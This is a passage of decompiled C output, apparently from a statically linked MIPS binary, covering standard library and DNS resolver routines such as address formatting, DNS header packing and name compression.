           (char)(uVar3 / 10) + (char)((uVar3 / 10) / 10) * -10 + '0';
    }
    bVar1 = *(byte *)(param_1 + iVar9);
    iVar8 = iVar2 + 2;
    iVar9 = iVar9 + 1;
    local_2e[iVar2 + -1] = 0x2e;
    *(byte *)((int)&local_30 + iVar2) = bVar1 % 10 + 0x30;
  }
  (&cStack_31)[iVar8] = '\0';
  uVar3 = (*(code *)PTR_FUN_00468d40)(&local_30);
  if (param_3 < uVar3) {
    puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    uVar6 = 0;
    *puVar4 = 0x1c;
  }
  else {
    uVar6 = (*(code *)PTR_FUN_00469044)(param_2,&local_30);
  }
  return uVar6;
}

// ---- FUN_0041ee90 @ 0041ee90 ----

undefined4 FUN_0041ee90(int param_1,int param_2,undefined4 param_3,undefined1 *param_4)

{
  bool bVar1;
  int iVar2;
  undefined4 *puVar3;
  ushort *puVar4;
  int iVar5;
  int iVar6;
  undefined4 uVar7;
  uint *puVar8;
  undefined1 *puVar9;
  uint *unaff_s3;
  uint local_70 [8];
  undefined1 local_50 [48];
  
  if (param_1 == 2) {
    uVar7 = (*(code *)(PTR_LAB_00468b50 + -0x1364))(param_2,param_3,param_4);
  }
  else {
    puVar8 = local_70;
    if (param_1 == 10) {
      (*(code *)PTR_FUN_00469208)(puVar8,0,0x20);
      iVar5 = 0;
      while( true ) {
        iVar2 = iVar5 / 2;
        bVar1 = 0xf < iVar5;
        puVar4 = (ushort *)(param_2 + iVar5);
        iVar5 = iVar5 + 2;
        if (bVar1) break;
        puVar8[iVar2] = (uint)*puVar4;
      }
      iVar2 = -1;
      iVar5 = -1;
      for (iVar6 = 0; iVar6 < 8; iVar6 = iVar6 + 1) {
        if (local_70[iVar6] == 0) {
          if (iVar5 == -1) {
            puVar8 = (uint *)0x1;
            iVar5 = iVar6;
          }
          else {
            puVar8 = (uint *)((int)puVar8 + 1);
          }
        }
        else if (iVar5 != -1) {
          if ((iVar2 == -1) || ((int)unaff_s3 < (int)puVar8)) {
            iVar2 = iVar5;
            unaff_s3 = puVar8;
          }
          iVar5 = -1;
        }
      }
      if ((iVar5 != -1) && ((iVar2 == -1 || ((int)unaff_s3 < (int)puVar8)))) {
        iVar2 = iVar5;
        unaff_s3 = puVar8;
      }
      if ((iVar2 != -1) && ((int)unaff_s3 < 2)) {
        iVar2 = -1;
      }
      puVar9 = local_50;
      for (iVar5 = 0; iVar5 < 8; iVar5 = iVar5 + 1) {
        if (((iVar2 == -1) || (iVar5 < iVar2)) || (iVar2 + (int)unaff_s3 <= iVar5)) {
          if (iVar5 != 0) {
            *puVar9 = 0x3a;
            puVar9 = puVar9 + 1;
          }
          if (((iVar5 == 6) && (iVar2 == 0)) &&
             ((unaff_s3 == (uint *)0x6 || ((unaff_s3 == (uint *)0x5 && (local_70[5] == 0xffff))))))
          {
            iVar5 = (*(code *)(PTR_LAB_00468b50 + -0x1364))
                              (param_2 + 0xc,puVar9,0x2e - ((int)puVar9 - (int)local_50));
            if (iVar5 == 0) {
              return 0;
            }
            iVar5 = (*(code *)PTR_FUN_00468d40)(puVar9);
            puVar9 = puVar9 + iVar5;
            break;
          }
          iVar6 = (*(code *)PTR_FUN_00468d54)(puVar9,PTR_LAB_00468b50 + 0x2db0,local_70[iVar5]);
          puVar9 = puVar9 + iVar6;
        }
        else if (iVar5 == iVar2) {
          *puVar9 = 0x3a;
          puVar9 = puVar9 + 1;
        }
      }
      if ((iVar2 != -1) && (iVar2 + (int)unaff_s3 == 8)) {
        *puVar9 = 0x3a;
        puVar9 = puVar9 + 1;
      }
      *puVar9 = 0;
      if (param_4 < puVar9 + (1 - (int)local_50)) {
        puVar3 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
        uVar7 = 0;
        *puVar3 = 0x1c;
      }
      else {
        uVar7 = (*(code *)PTR_FUN_00469044)(param_3);
      }
    }
    else {
      puVar3 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      *puVar3 = 0x7c;
      uVar7 = 0;
    }
  }
  return uVar7;
}

// ---- FUN_0041f1f0 @ 0041f1f0 ----

undefined4 FUN_0041f1f0(undefined4 param_1)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 local_10 [2];
  
  iVar1 = (*(code *)PTR_FUN_00468b78)(param_1,local_10);
  uVar2 = 0xffffffff;
  if (iVar1 != 0) {
    uVar2 = local_10[0];
  }
  return uVar2;
}

// ---- FUN_0041f240 @ 0041f240 ----

undefined4 FUN_0041f240(undefined4 *param_1,undefined1 *param_2,int param_3)

{
  byte bVar1;
  undefined4 uVar2;
  
  uVar2 = 0xffffffff;
  if (0xb < param_3) {
    *param_2 = *(undefined1 *)((int)param_1 + 2);
    param_2[1] = (char)*param_1;
    bVar1 = 0x80;
    if (param_1[1] == 0) {
      bVar1 = 0;
    }
    param_2[2] = bVar1 | (param_1[4] != 0) << 1 |
                 param_1[5] != 0 | (param_1[3] != 0) << 2 | (byte)((param_1[2] & 0xf) << 3);
    bVar1 = 0x80;
    if (param_1[6] == 0) {
      bVar1 = 0;
    }
    uVar2 = 0xc;
    param_2[3] = bVar1 | (byte)param_1[7] & 0xf;
    param_2[4] = *(undefined1 *)((int)param_1 + 0x22);
    param_2[5] = (char)param_1[8];
    param_2[6] = *(undefined1 *)((int)param_1 + 0x26);
    param_2[7] = (char)param_1[9];
    param_2[8] = *(undefined1 *)((int)param_1 + 0x2a);
    param_2[9] = (char)param_1[10];
    param_2[10] = *(undefined1 *)((int)param_1 + 0x2e);
    param_2[0xb] = (char)param_1[0xb];
  }
  return uVar2;
}

// ---- FUN_0041f350 @ 0041f350 ----

undefined4 FUN_0041f350(ushort *param_1,uint *param_2)

{
  *param_2 = (uint)*param_1;
  param_2[1] = (uint)(int)*(char *)(param_1 + 1) >> 0x1f;
  param_2[2] = *(byte *)(param_1 + 1) >> 3 & 0xf;
  param_2[3] = *(byte *)(param_1 + 1) >> 2 & 1;
  param_2[4] = *(byte *)(param_1 + 1) >> 1 & 1;
  param_2[5] = *(byte *)(param_1 + 1) & 1;
  param_2[6] = (uint)(int)*(char *)((int)param_1 + 3) >> 0x1f;
  param_2[7] = *(byte *)((int)param_1 + 3) & 0xf;
  param_2[8] = (uint)param_1[2];
  param_2[9] = (uint)param_1[3];
  param_2[10] = (uint)param_1[4];
  param_2[0xb] = (uint)param_1[5];
  return 0xc;
}

// ---- FUN_0041f440 @ 0041f440 ----

int FUN_0041f440(undefined4 *param_1,int param_2,int param_3)

{
  int iVar1;
  undefined1 *puVar2;
  
  iVar1 = (*(code *)PTR_FUN_00468d7c)(*param_1);
  if (-1 < iVar1) {
    puVar2 = (undefined1 *)(param_2 + iVar1);
    if (param_3 - iVar1 < 4) {
      iVar1 = -1;
    }
    else {
      iVar1 = iVar1 + 4;
      *puVar2 = *(undefined1 *)((int)param_1 + 6);
      puVar2[1] = (char)param_1[1];
      puVar2[2] = *(undefined1 *)((int)param_1 + 10);
      puVar2[3] = (char)param_1[2];
    }
  }
  return iVar1;
}

// ---- FUN_0041f4f0 @ 0041f4f0 ----

int FUN_0041f4f0(void)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_FUN_00469000)();
  if (-1 < iVar1) {
    iVar1 = iVar1 + 4;
  }
  return iVar1;
}

// ---- FUN_0041f540 @ 0041f540 ----

int FUN_0041f540(int param_1,int param_2,int param_3,undefined4 *param_4)

{
  int iVar1;
  undefined4 uVar2;
  uint uVar3;
  ushort *puVar4;
  int iVar5;
  int iVar6;
  undefined1 auStack_120 [256];
  
  iVar1 = (*(code *)PTR_FUN_004690e8)(param_1,param_2,auStack_120,0x100);
  param_2 = param_2 + iVar1;
  iVar5 = (param_3 - param_2) + -10;
  iVar6 = iVar1;
  if ((-1 < iVar1) && (puVar4 = (ushort *)(param_1 + param_2), iVar6 = iVar5, -1 < iVar5)) {
    uVar2 = (*(code *)PTR_FUN_00469390)(auStack_120);
    *param_4 = uVar2;
    param_4[1] = (uint)*puVar4;
    param_4[2] = (uint)puVar4[1];
    param_4[3] = (uint)*(byte *)(puVar4 + 3) << 8 |
                 (uint)*(byte *)(puVar4 + 2) << 0x18 | (uint)*(byte *)((int)puVar4 + 5) << 0x10 |
                 (uint)*(byte *)((int)puVar4 + 7);
    uVar3 = (uint)puVar4[4];
    param_4[6] = param_2 + 10;
    param_4[5] = puVar4 + 5;
    param_4[4] = uVar3;
    iVar6 = iVar1 + uVar3 + 10;
    if (iVar5 < (int)uVar3) {
      iVar6 = -1;
    }
  }
  return iVar6;
}

// ---- FUN_0041f6a0 @ 0041f6a0 ----

void FUN_0041f6a0(void)

{
  undefined *puVar1;
  int iVar2;
  
  puVar1 = PTR_LAB_00468b50;
  iVar2 = (*(code *)PTR_FUN_00468c40)(PTR_LAB_00468b50 + 0x2db4,PTR_LAB_00468b50 + 0x87c);
  if (iVar2 == 0) {
    (*(code *)PTR_FUN_00468c40)(PTR_LAB_00468b50 + 0x2dc0,puVar1 + 0x87c);
    return;
  }
  return;
}

// ---- FUN_0041f70c @ 0041f70c ----

undefined4
FUN_0041f70c(int param_1,undefined4 param_2,int param_3,int param_4,undefined4 *param_5,
            undefined4 *param_6,uint param_7,undefined4 *param_8,undefined4 *param_9)

{
  bool bVar1;
  undefined *puVar2;
  char *pcVar3;
  undefined4 *puVar4;
  undefined1 *puVar5;
  undefined4 *puVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  uint uVar10;
  char *pcVar11;
  char *pcVar12;
  undefined4 uVar13;
  int local_res0;
  char *local_30;
  undefined4 *local_2c;
  
  uVar10 = -(int)param_6 & 3;
  if (uVar10 != 0) {
    bVar1 = param_7 < uVar10;
    param_7 = param_7 - uVar10;
    if (bVar1) {
      return 0x22;
    }
    param_6 = (undefined4 *)((int)param_6 + uVar10);
  }
  if (0x1f < param_7) {
    uVar10 = param_7 - 0x20;
    if (param_4 == 1) {
      local_2c = (undefined4 *)0x0;
      local_30 = (char *)0x0;
      puVar4 = (undefined4 *)0x0;
      pcVar12 = (char *)(param_6 + 8);
      local_res0 = param_1;
LAB_0041f8e8:
      uVar13 = 1;
      *param_9 = 1;
LAB_0041fabc:
      do {
        iVar9 = (*(code *)PTR_FUN_00468c44)(pcVar12,uVar10,local_res0);
        if (iVar9 == 0) {
LAB_0041fadc:
          if (param_4 != 1) {
            (*(code *)PTR_FUN_00468c48)(local_res0);
            return uVar13;
          }
          return uVar13;
        }
        puVar5 = (undefined1 *)(*(code *)PTR_FUN_00468b70)(pcVar12,0x23);
        if (puVar5 != (undefined1 *)0x0) {
          *puVar5 = 0;
        }
        iVar9 = 0;
        pcVar11 = pcVar12;
LAB_0041f9b8:
        iVar7 = (int)*pcVar11;
        while (iVar7 != 0) {
          while( true ) {
            if (*pcVar11 == 0) goto LAB_0041f9c8;
            if ((*(ushort *)(*pcVar11 * 2 + *(int *)PTR_PTR_004693cc) & 0x20) == 0) break;
            *pcVar11 = '\0';
            pcVar11 = pcVar11 + 1;
          }
          pcVar3 = pcVar11;
          if (iVar9 < 7) {
            puVar6 = param_6 + iVar9;
            iVar9 = iVar9 + 1;
            *puVar6 = pcVar11;
          }
          while( true ) {
            pcVar11 = pcVar3;
            iVar7 = (int)*pcVar11;
            if (iVar7 == 0) break;
            pcVar3 = pcVar11 + 1;
            if ((*(ushort *)(iVar7 * 2 + *(int *)PTR_PTR_004693cc) & 0x20) != 0) goto LAB_0041f9b8;
          }
        }
LAB_0041f9c8:
        param_6[iVar9] = 0;
      } while (iVar9 < 2);
      if (param_4 == 1) goto LAB_0041fadc;
      iVar7 = 1;
      if (param_4 == 2) {
        iVar9 = (*(code *)PTR_FUN_00468bcc)(param_2,*param_6);
        if (iVar9 != 0) goto LAB_0041fabc;
      }
      else {
        while ((iVar7 < iVar9 &&
               (iVar8 = (*(code *)PTR_FUN_00469388)(param_2,param_6[iVar7]), iVar8 != 0))) {
          iVar7 = iVar7 + 1;
        }
        if (iVar9 <= iVar7) goto LAB_0041fabc;
      }
      if ((param_3 == 2) && (iVar9 = (*(code *)PTR_FUN_00468f34)(2,*param_6,local_30), 0 < iVar9)) {
        *local_2c = local_30;
        local_2c[1] = 0;
        *param_5 = param_6[1];
        param_5[2] = 2;
        param_5[3] = 4;
        param_5[4] = local_2c;
      }
      else {
        uVar13 = 2;
        if (param_3 != 10) goto LAB_0041fabc;
        iVar9 = (*(code *)PTR_FUN_00468f34)(10,*param_6,local_30);
        if (iVar9 < 1) {
          uVar13 = 2;
          goto LAB_0041fabc;
        }
        puVar4[1] = 0;
        *puVar4 = local_30;
        *param_5 = param_6[1];
        param_5[2] = 10;
        param_5[3] = 0x10;
        param_5[4] = puVar4;
      }
      uVar13 = 0;
      param_5[1] = param_6 + 2;
      *param_8 = param_5;
      goto LAB_0041fadc;
    }
    *param_9 = 0xffffffff;
    if ((((3 < uVar10) && (7 < param_7 - 0x24)) && (0xf < uVar10)) &&
       (uVar10 = param_7 - 0x38, 7 < param_7 - 0x30)) {
      local_2c = param_6 + 9;
      puVar4 = param_6 + 0xc;
      if (uVar10 < param_7 - 0x2c) {
        pcVar12 = (char *)(param_6 + 0xe);
      }
      else {
        pcVar12 = (char *)(param_6 + 0xb);
        uVar10 = param_7 - 0x2c;
      }
      if (0x4f < uVar10) {
        local_res0 = (*(code *)PTR_FUN_00468c68)();
        puVar2 = PTR_FUN_00468e48;
        local_30 = (char *)(param_6 + 8);
        if (local_res0 == 0) {
          *param_8 = 0;
          puVar4 = (undefined4 *)(*(code *)puVar2)();
          return *puVar4;
        }
        goto LAB_0041f8e8;
      }
    }
  }
  return 0x22;
}

// ---- FUN_0041fb40 @ 0041fb40 ----

undefined4 FUN_0041fb40(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1049;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1049;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0041fba0 @ 0041fba0 ----

undefined4 FUN_0041fba0(undefined2 *param_1,int param_2)

{
  longlong lVar1;
  
  if (*(short *)(param_2 + 0xe) == 0) {
    *(undefined4 *)(param_2 + 0x10) = 5;
    *(undefined2 *)(param_2 + 0xc) = 0xb;
    *(undefined4 *)(param_2 + 0x14) = 0xdeece66d;
    *(undefined2 *)(param_2 + 0xe) = 1;
  }
  lVar1 = (ulonglong)CONCAT22(param_1[1],*param_1) * (ulonglong)*(uint *)(param_2 + 0x14) +
          CONCAT44(*(uint *)(param_2 + 0x14) * (uint)(ushort)param_1[2] +
                   *(int *)(param_2 + 0x10) * CONCAT22(param_1[1],*param_1),
                   (uint)*(ushort *)(param_2 + 0xc));
  param_1[2] = (short)((ulonglong)lVar1 >> 0x20);
  param_1[1] = (short)((ulonglong)lVar1 >> 0x10);
  *param_1 = (short)lVar1;
  return 0;
}

// ---- FUN_0041fc70 @ 0041fc70 ----

int FUN_0041fc70(int param_1)

{
  if (param_1 + 0x80U < 0x180) {
    param_1 = (int)*(short *)(param_1 * 2 + *(int *)PTR_PTR_00469154);
  }
  return param_1;
}

// ---- FUN_0041fcb0 @ 0041fcb0 ----

void FUN_0041fcb0(char *param_1)

{
  char *pcVar1;
  char *pcVar2;
  
  pcVar1 = PTR_LAB_00468b50 + 0x2dd6;
  pcVar2 = pcVar1;
  if ((param_1 != (char *)0x0) && (*param_1 != '\0')) {
    pcVar1 = param_1;
    pcVar2 = PTR_LAB_00468b50 + 0x2dd4;
  }
  (*(code *)PTR_LAB_00468f68)
            (*(undefined4 *)PTR_PTR_00468ef4,PTR_LAB_00468b50 + 0x2dd8,pcVar1,pcVar2);
  return;
}

// ---- FUN_0041fd60 @ 0041fd60 ----

void FUN_0041fd60(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 local_res8;
  undefined4 local_resc;
  
  local_res8 = param_3;
  local_resc = param_4;
  (*(code *)PTR_FUN_0046932c)(param_1,0xffffffff,param_2,&local_res8);
  return;
}

// ---- FUN_0041fdb0 @ 0041fdb0 ----

int FUN_0041fdb0(byte *param_1,byte *param_2)

{
  byte bVar1;
  int iVar2;
  
  iVar2 = 0;
  while ((param_1 == param_2 ||
         (iVar2 = (int)*(short *)((uint)*param_1 * 2 + *(int *)PTR_PTR_00469154) -
                  (int)*(short *)((uint)*param_2 * 2 + *(int *)PTR_PTR_00469154), iVar2 == 0))) {
    bVar1 = *param_1;
    param_2 = param_2 + 1;
    param_1 = param_1 + 1;
    if (bVar1 == 0) {
      return iVar2;
    }
  }
  return iVar2;
}

// ---- FUN_0041fe20 @ 0041fe20 ----

undefined * FUN_0041fe20(int param_1)

{
  bool bVar1;
  int iVar2;
  uint uVar3;
  
  uVar3 = 0;
  do {
    iVar2 = uVar3 * 8;
    bVar1 = 0x11 < uVar3;
    uVar3 = uVar3 + 1;
    if (bVar1) {
      return PTR_LAB_00468b50 + 0x2de0;
    }
  } while (*(int *)(PTR_LAB_00468b50 + iVar2 + 0x2fe0) != param_1);
  return PTR_LAB_00468b50 + *(int *)((int)(PTR_LAB_00468b50 + iVar2 + 0x2fe0) + 4) + 0x3070;
}

// ---- FUN_0041fe80 @ 0041fe80 ----

void FUN_0041fe80(void)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_FUN_00468bb8)();
  (*(code *)PTR_FUN_00468d34)(*(undefined4 *)(iVar1 + 0x9c));
  return;
}

// ---- FUN_0041fec0 @ 0041fec0 ----

void FUN_0041fec0(void)

{
  undefined4 uVar1;
  
  uVar1 = (*(code *)PTR_FUN_00468c6c)();
  (*(code *)PTR_FUN_004691a8)(uVar1,*(undefined4 *)PTR_PTR_00468ef4);
  return;
}

// ---- FUN_0041ff08 @ 0041ff08 ----

undefined4 FUN_0041ff08(void)

{
  int iVar1;
  undefined4 uVar2;
  
  iVar1 = (*(code *)PTR_FUN_00468bb8)();
  if (*(int *)(iVar1 + 0x9c) == 0) {
    uVar2 = (*(code *)PTR_FUN_00469260)(0x100);
    *(undefined4 *)(iVar1 + 0x9c) = uVar2;
  }
  return *(undefined4 *)(iVar1 + 0x9c);
}

// ---- FUN_0041ff70 @ 0041ff70 ----

int FUN_0041ff70(undefined4 param_1)

{
  int iVar1;
  int *piVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  undefined1 *puVar6;
  undefined1 auStack_418 [1024];
  
  iVar1 = (*(code *)(PTR_LAB_00468b50 + -0xf8))();
  if (iVar1 == 0) {
    return 0;
  }
  piVar2 = (int *)(*(code *)PTR_FUN_00468bd0)();
  iVar3 = (*(code *)PTR_FUN_00468d54)(iVar1,PTR_LAB_00468b50 + 0x2dfc,param_1);
  iVar3 = iVar1 + iVar3;
  uVar4 = (*(code *)PTR_FUN_00468c6c)(*piVar2);
  (*(code *)PTR_FUN_00469044)(iVar3,uVar4);
  iVar5 = (*(code *)PTR_FUN_00468d40)(iVar3);
  puVar6 = (undefined1 *)(iVar3 + iVar5);
  if (*piVar2 == 0xc) {
    (*(code *)PTR_FUN_00469044)(puVar6,PTR_LAB_00468b50 + 0x2e04);
    iVar3 = (*(code *)PTR_FUN_00468d40)(puVar6);
    puVar6 = puVar6 + iVar3;
    (*(code *)PTR_FUN_004693bc)(piVar2[2],auStack_418,0x400);
    (*(code *)PTR_FUN_00469044)(puVar6,auStack_418);
    iVar3 = (*(code *)PTR_FUN_00468d40)(puVar6);
  }
  else {
    if (*piVar2 != 0xe) goto LAB_00420148;
    (*(code *)PTR_FUN_00469044)(puVar6,PTR_LAB_00468b50 + 0x2e04);
    iVar3 = (*(code *)PTR_FUN_00468d40)(puVar6);
    puVar6 = puVar6 + iVar3;
    uVar4 = (*(code *)PTR_FUN_00468c6c)(piVar2[1]);
    (*(code *)PTR_FUN_00469044)(puVar6,uVar4);
    iVar3 = (*(code *)PTR_FUN_00468d40)(puVar6);
  }
  puVar6 = puVar6 + iVar3;
LAB_00420148:
  puVar6[1] = 0;
  *puVar6 = 10;
  return iVar1;
}

// ---- FUN_00420174 @ 00420174 ----

void FUN_00420174(void)

{
  undefined4 uVar1;
  
  uVar1 = (*(code *)PTR_FUN_00468c70)();
  (*(code *)PTR_FUN_004691a8)(uVar1,*(undefined4 *)PTR_PTR_00468ef4);
  return;
}

// ---- FUN_004201bc @ 004201bc ----

int FUN_004201bc(int param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  int iVar5;
  undefined1 *puVar6;
  uint local_428;
  undefined4 local_424;
  undefined4 local_420;
  
  iVar1 = (*(code *)(PTR_LAB_00468b50 + -0xf8))();
  if (iVar1 == 0) {
    iVar1 = 0;
  }
  else {
    (**(code **)(*(int *)(param_1 + 4) + 8))(param_1,&local_428);
    iVar2 = (*(code *)PTR_FUN_00468d54)(iVar1,PTR_LAB_00468b50 + 0x2dfc,param_2);
    iVar2 = iVar1 + iVar2;
    uVar3 = (*(code *)PTR_FUN_00468c6c)(local_428);
    (*(code *)PTR_FUN_00469044)(iVar2,uVar3);
    iVar4 = (*(code *)PTR_FUN_00468d40)(iVar2);
    if (local_428 < 0x12) {
      iVar1 = (*(code *)(&_gp_1 + *(int *)(PTR_LAB_00468b50 + local_428 * 4 + 0x2e90)))();
      return iVar1;
    }
    iVar5 = (*(code *)PTR_FUN_00468d54)(iVar2 + iVar4,PTR_LAB_00468b50 + 0x2e70,local_424,local_420)
    ;
    puVar6 = (undefined1 *)(iVar2 + iVar4 + iVar5);
    *puVar6 = 10;
    puVar6[1] = 0;
  }
  return iVar1;
}

// ---- FUN_00420440 @ 00420440 ----

void FUN_00420440(void)

{
  undefined4 uVar1;
  
  uVar1 = (*(code *)PTR_FUN_00468c74)();
  (*(code *)PTR_FUN_004691a8)(uVar1,*(undefined4 *)PTR_PTR_00468ef4);
  return;
}

// ---- FUN_00420490 @ 00420490 ----

int FUN_00420490(char *param_1,int param_2,int param_3)

{
  undefined *puVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  undefined1 *puVar6;
  int iVar7;
  
  iVar7 = 0;
  do {
    if ((param_1 == (char *)0x0) || (*param_1 == '\0')) break;
    iVar4 = (*(code *)PTR_FUN_00468b70)(param_1,0x2e);
    uVar5 = iVar4 - (int)param_1;
    if (iVar4 == 0) {
      uVar5 = (*(code *)PTR_FUN_00468d40)(param_1);
    }
    puVar1 = PTR_FUN_00469090;
    iVar2 = param_3 - iVar7;
    iVar3 = iVar7 + 1;
    puVar6 = (undefined1 *)(param_2 + iVar7);
    iVar7 = iVar3 + uVar5;
    if (uVar5 == 0) goto LAB_00420580;
    if (iVar2 - 1U <= uVar5) {
      return -1;
    }
    *puVar6 = (char)uVar5;
    (*(code *)puVar1)(param_2 + iVar3,param_1,uVar5);
    param_1 = (char *)(iVar4 + 1);
  } while (iVar4 != 0);
  if (param_3 < 1) {
LAB_00420580:
    iVar4 = -1;
  }
  else {
    iVar4 = iVar7 + 1;
    *(undefined1 *)(param_2 + iVar7) = 0;
  }
  return iVar4;
}

// ---- FUN_004205b0 @ 004205b0 ----

int FUN_004205b0(int param_1,uint param_2,int param_3,uint param_4)

{
  bool bVar1;
  undefined1 *puVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  
  if (param_1 == 0) {
LAB_004206d0:
    iVar7 = -1;
  }
  else {
    bVar1 = true;
    iVar7 = 0;
    uVar3 = 0;
    while (uVar4 = (uint)*(byte *)(param_1 + param_2), uVar4 != 0) {
      if (bVar1) {
        iVar7 = iVar7 + 1;
      }
      iVar5 = param_2 + 1;
      if ((uVar4 & 0xc0) == 0xc0) {
        if (bVar1) {
          iVar7 = iVar7 + 1;
        }
        param_2 = (uVar4 & 0x3f) << 8 | (uint)*(byte *)(param_1 + iVar5);
        bVar1 = false;
      }
      else {
        uVar6 = uVar3 + uVar4 + 1;
        if (param_4 <= uVar6) goto LAB_004206d0;
        (*(code *)PTR_FUN_00469090)(param_3 + uVar3,param_1 + iVar5,uVar4);
        param_2 = iVar5 + uVar4;
        if (bVar1) {
          iVar7 = iVar7 + uVar4;
        }
        puVar2 = (undefined1 *)(param_3 + uVar3 + uVar4);
        uVar3 = uVar6;
        if (*(char *)(param_1 + param_2) == '\0') {
          *puVar2 = 0;
        }
        else {
          *puVar2 = 0x2e;
        }
      }
    }
    if (bVar1) {
      iVar7 = iVar7 + 1;
    }
  }
  return iVar7;
}

// ---- FUN_00420710 @ 00420710 ----

int FUN_00420710(int param_1,int param_2)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  
  iVar3 = param_2;
  if (param_1 == 0) {
    return -1;
  }
  do {
    uVar2 = (uint)*(byte *)(param_1 + iVar3);
    iVar1 = iVar3 + 1;
    if (uVar2 == 0) {
LAB_00420750:
      return iVar1 - param_2;
    }
    if ((uVar2 & 0xc0) == 0xc0) {
      iVar1 = iVar3 + 2;
      goto LAB_00420750;
    }
    iVar3 = iVar1 + uVar2;
  } while( true );
}

// ---- FUN_00420760 @ 00420760 ----

void FUN_00420760(void)

{
  undefined4 *puVar1;
  code *pcVar2;
  
  puVar1 = (undefined4 *)(PTR_00468b4c + 0x4004);
  pcVar2 = *(code **)(PTR_00468b4c + 0x4004);
  while (pcVar2 != (code *)0xffffffff) {
    puVar1 = puVar1 + -1;
    (*pcVar2)();
    pcVar2 = (code *)*puVar1;
  }
  return;
}
